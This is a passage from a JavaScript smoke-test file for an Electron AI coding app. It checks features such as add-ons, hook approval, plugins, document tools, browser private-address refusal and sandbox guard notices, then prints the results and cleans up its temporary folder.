    windowPresent: probe.windowMethods === 4 && probe.windowState?.ok === true && probe.windowState.data.zoom === 1 && probe.windowState.data.fullScreen === false
      && probe.windowControls === true && probe.noBalance?.ok === true && probe.noBalance.data === null && win.webContents.listenerCount('context-menu') >= 1,
    // The logo files are in the package and load: one in each of the 18 rows.
    hubLogos: probe.hubLocalLogos === 18,
    // Every feature section ran to its end (a section that threw is named in features.values.sections).
    // Add-ons (lib/add-ons.cjs): off for every chat is off, and the choice is main's to keep.
    addOnsApi: Boolean(feature('addOns').ids?.startsWith('documents,browser,computer') && feature('addOns').on === 'true,false,true'
      && feature('addOns').tokens > 500 && feature('addOns').refused === 'INVALID_ADD_ON,INVALID_ADD_ON' && feature('addOns').direct === false && feature('addOns').told === 2
      && /^add-on off: named=false, Error: .*Documents is switched off/.test(feature('addOns').refusedText)),
    featureSectionsRan: Boolean(features && !features.error && features.values && Object.keys(features.values.sections || {}).length === 0),
    // One agent: the empty chat names it, and nothing in the window offers another one.
    productPills: Boolean(feature('products').name === 'ScaleMax Code' && feature('products').choices === 0),
    // A new chat's request is answered and stores no product.
    productOnRequest: Boolean(/^product: \w+, computer: (true|false)$/.test(feature('products').freshReply || '') && feature('products').freshStored === ''),
    // A chat an earlier version started in Code keeps that, and its request carries Code's working
    // agreement and no computer tools.
    productStaysWithTask: Boolean(feature('products').oldReply === 'product: Code, computer: false' && feature('products').oldStored === 'coding'),
    // Tabs open and close without touching the chat; every page and panel shows alone.
    shellWorks: Boolean(['oneDraft', 'twoTabs', 'closed', 'home', 'listed', 'reopened', 'backHome', 'beside', 'sideClosed'].every((name) => feature('shell')[name] === true)
      && feature('shell').sections === 'long-chats' && feature('shell').settingsTitle === 'Long chats'
      && feature('shell').panels === 'apps,tools,skills,advanced' && feature('shell').side === 'files,changes,terminal,usage'),
    // A request starts with the everyday tools and use_addon; everything else is an add-on.
    googleAbsentUnconnected: Boolean(workingTools.length === 18 && workingTools.at(-1) === 'use_addon'
      && !workingTools.some((name) => /^(gmail|drive|calendar|computer|browser|spec|mcp|document_write)_/.test(name))),
    // Presence only: the Google status channel answers with each service's tool count and no
    // client id (the shipped build has none, so it cannot say more here).
    googleStatusPresent: Boolean(feature('google').ok && feature('google').hosted === false
      && feature('google').counts === '{"gmail":4,"google-drive":3,"google-calendar":3}' && !/googleusercontent/.test(feature('google').raw || '')),
    // A project skill: in Settings, as /smoke-skill, listed in the instructions and loaded by the model.
    skillInPreferences: Boolean(feature('skill').inPreferences && feature('skill').slashSkill),
    skillLoaded: Boolean(/^skill: listed=true, loaded=true/.test(feature('skill').text || '') && /Skills\.skill:true/.test(feature('skill').calls || '')),
    // Project hooks wait for approval; allowed, SessionStart's words reach the request and a failed
    // read runs PostToolUseFailure.
    hooksWaitForApproval: Boolean(feature('hooks').pendingBefore && /SessionStart/.test(feature('hooks').events || '')
      && /PostToolUseFailure/.test(feature('hooks').events || '') && feature('hooks').approvedOk && feature('hooks').approvedAfter),
    hookEventsFire: Boolean(/^hooks: session=true, failure=true/.test(feature('hooks').text || '')),
    // A plugin from a local folder: its command and skill at once, its hook only once allowed.
    pluginFromFolder: Boolean(feature('plugin').installed && feature('plugin').installed.name === 'smoke-plugin' && feature('plugin').installed.enabled === true
      && feature('plugin').installed.commands === 'smoke-plugin:hello' && feature('plugin').installed.skills === 'smoke-plugin:smoke-plugin-skill'
      && feature('plugin').pluginCommand),
    pluginHookWaits: Boolean(feature('plugin').installed && feature('plugin').installed.pending === true && feature('plugin').installed.hookEvents === 'UserPromptSubmit'
      && feature('plugin').listedPending && feature('plugin').waitingText === 'plugin hook: false'),
    pluginHookRunsOnceAllowed: Boolean(feature('plugin').allowedOk && feature('plugin').approvedAfter
      && feature('plugin').runningText === 'plugin hook: true' && feature('plugin').removed),
    // The round budget: 400 in both products where main reads it; a budget set there reaches the
    // tool loop, which ends the reply with the limit note, and Continue under it goes on.
    roundBudget: Boolean(features && features.roundsDefault === '400' && features.rounds && !features.roundsError
      && features.rounds.text === `limit note: ${SMOKE_ROUNDS}` && features.rounds.limit === `{"reason":"rounds","rounds":${SMOKE_ROUNDS}}`
      && features.rounds.note.includes(`after ${SMOKE_ROUNDS} steps`) && features.rounds.continueShown
      && features.rounds.continued && features.rounds.followUp && features.rounds.secondText === `limit note: ${SMOKE_ROUNDS}`
      && features.rounds.hoursValue === '8'),
    // Word, Excel and PowerPoint written through the document tools and read back.
    officeDocuments: Boolean(/docx=true, xlsx=true, pptx=true/.test(feature('documents').text || '')
      && features && ['docx', 'xlsx', 'pptx'].every((kind) => features.disk[kind] === 'PK\u0003\u0004')),
    // A PDF printed in the hidden window, then read back.
    pdfDocument: Boolean(/pdf=true/.test(feature('documents').text || '') && features && features.disk.pdf === '%PDF'),
    // The four files are in the reply's changes as binary files.
    documentsInChanges: feature('documents').changes === 'smoke.docx:binary,smoke.pdf:binary,smoke.pptx:binary,smoke.xlsx:binary',
    // Reading a document runs in the helper process (seen in Electron's process list while the
    // reads ran), main never loaded the parser, and nothing loaded the libraries before the first call.
    documentReadInHelper: Boolean(features && features.helpers.length >= 1 && features.parserInMain === false
      && features.documentsLoadedBefore === false && /docx=true/.test(feature('documents').text || '')),
    // The app's own data: from a folder whose link leads to the profile, the state file is refused.
    appDataGuard: Boolean(/own data folder/.test(feature('appData').text || '') && !/"settings"/.test(feature('appData').text || '')
      && features && !features.disk.profileLink && features.disk.stateFileThere === true && features.disk.tmpNotesWritten === false),
    // The browser family in both products; a loopback page opens and its snapshot reads it; off
    // closes its tabs and its window.
    browserLoopbackPage: Boolean(/^browser: opened=true, heading=true/.test(feature('browser').text || '') && feature('browser').state && feature('browser').state.tabs >= 1
      && feature('browser').closed === true),
    // A private address is refused by the browser.
    browserPrivateRefused: Boolean(/\| private: .*private network/.test(feature('browser').text || '')),
    // Background replies: a reply the window let go of is saved by main and the window is told;
    // one it kept is not; nothing is let go of for an unknown id.
    backgroundReplyLetGo: Boolean(feature('background').attached && feature('background').unknown === '{"accepted":true,"detached":[]}'
      && feature('background').keptOk && feature('background').keptSaved === false
      && feature('background').letGo === '{"accepted":true,"detached":["smoke-background-let-go"]}'
      && feature('background').savedByMain && feature('background').text === SLOW_TEXT
      && (feature('background').finished || '').split(',').includes('smoke-background-let-go')),
    // "Schedule" on Home and as the page's title, its switch in plain words; no "Automation" left.
    scheduledTaskWording: Boolean(feature('wording').sidebar === 'Schedule' && feature('wording').page === 'Schedule' && feature('wording').prefs === 'Background'
      && /schedules/.test(feature('wording').background || '') && feature('wording').oldWord === false),
    settingsPagesWork: Boolean(feature('settingsPages').tokens === 200000 && feature('settingsPages').waits === true && feature('settingsPages').both === 'manual,true'
      && feature('settingsPages').back === 'basic,false,400000' && feature('settingsPages').id === 'auto-compact-toggle' && feature('settingsPages').opened === 'Long chats'),
    // Presence only: the updates view answers with its method field (null, since the smoke run
    // never checks for updates, main.js scheduleUpdateChecks) and the package version.
    updatesViewPresent: Boolean(feature('updates').ok && feature('updates').hasMethod && feature('updates').method === null
      && feature('updates').current === require('../package.json').version),
    // The Linux sandbox guard's notice: its channel answers; hidden while nothing waits; an item
    // main lists shows with its words and its two choices (Set aside off while commands run), and
    // the notice hides again when the list empties. A guard that already listed something on this
    // machine shows the notice instead.
    guardNotice: Boolean(feature('guard').listOk && probe.guardNoticeShown === false && (feature('guard').count > 0
      ? !feature('guard').noticeHidden
      : (feature('guard').noticeHidden && features.guardNotice && features.guardNotice.shown && features.guardNotice.shown.hidden === false
        && features.guardNotice.shown.text === '.git/hooks in "smoke-guard-folder" appeared or changed while a smoke command ran. It could run code outside the sandbox, so ScaleMax runs no Git or hooks there until you choose.'
        && features.guardNotice.shown.buttons === 'Trust it:on,Set aside:off'
        && features.guardNotice.cleared && features.guardNotice.cleared.hidden === true))),
    // Linux without bubblewrap: Settings gets the reason there is no sandbox.
    ...(process.platform === 'linux' && !SANDBOXED ? { linuxSandboxReason: Boolean((feature('guard').sandboxReason || '').length > 0) } : {}),
    // macOS: a sandboxed command cannot reach a tmux socket; the project's own socket still works.
    ...(process.platform === 'darwin' && SANDBOXED ? { macUserSocketsClosed: Boolean(/tmux=[1-9]/.test(feature('sockets').text || '') && /project=0/.test(feature('sockets').text || '')) } : {}),
    noConsoleErrors: errors.length === 0,
    workspaceRoot: Boolean(workspace && workspace.root),
    workspaceListsFile: Boolean(workspace && Array.isArray(workspace.names) && workspace.names.includes('hello.txt')),
    workspaceRead: Boolean(workspace && workspace.before === 'hello world'),
    workspaceWrite: Boolean(workspace && workspace.wrote && workspace.after === 'updated content'),
    workspaceTerminal: Boolean(workspace && workspace.terminalOk && workspace.terminalExit === 0),
    workspaceFiles: Boolean(workspace && workspace.filesOk && workspace.picture === 1),
    documentViewer: Boolean(framed && ['paper.pdf', 'letter.docx', 'numbers.xlsx', 'talk.pptx'].every((name) => framed.documents[name]?.bridge === 'undefined')),
    pagePreview: Boolean(framed?.page && framed.page.beside === '{"word":"beside"}' && framed.page.rules === 1),
    pageKeptIn: Boolean(framed?.page && framed.page.bridge === 'undefined' && framed.page.away === 'refused' && framed.page.reached === 0 && framed.page.stayed === true && framed.page.offline === true
      && /^scalemax-page:\/\/w/.test(framed.page.own)),
    workspaceEditorTab: Boolean(workspace && workspace.uiTabs === 1 && workspace.uiTitle === 'hello.txt'),
    ...(liveKey ? {
      // Discover picks whichever official endpoint authenticates the key.
      liveDiscoverBase: Boolean(live && ['https://api.scalemax.pro/v1', 'https://api.scalemax.pro/token/v1'].includes(live.baseUrl)),
      liveModelCount: Boolean(live && live.modelCount > 0),
      liveConfigured: Boolean(live && live.configured),
      liveChatReply: Boolean(live && live.reply),
      liveStreaming: Boolean(live && live.countDeltas >= 3 && live.countHasEighty),
      liveCleared: Boolean(live && live.cleared === false),
    } : {}),
  } : { probeFailed: false };

  const ok = probe !== null && Object.values(checks).every(Boolean);
  console.log('SMOKE_RESULT ' + JSON.stringify({ ok, checks, probe, e2e, features, automation, workspace, live, framed, report, errors, logs }, null, 2));
  // The smoke run owns its throwaway userData directory; never leave it behind.
  try {
    fs.rmSync(path.join(os.tmpdir(), 'scalemax-smoke-' + process.pid), { recursive: true, force: true });
    fs.rmSync(SMOKE_REFUSED, { force: true });
  } catch (error) {
    console.error('SMOKE_CLEANUP_FAILED ' + error.message);
  }
  return ok ? 0 : 1;
}

module.exports = { run };
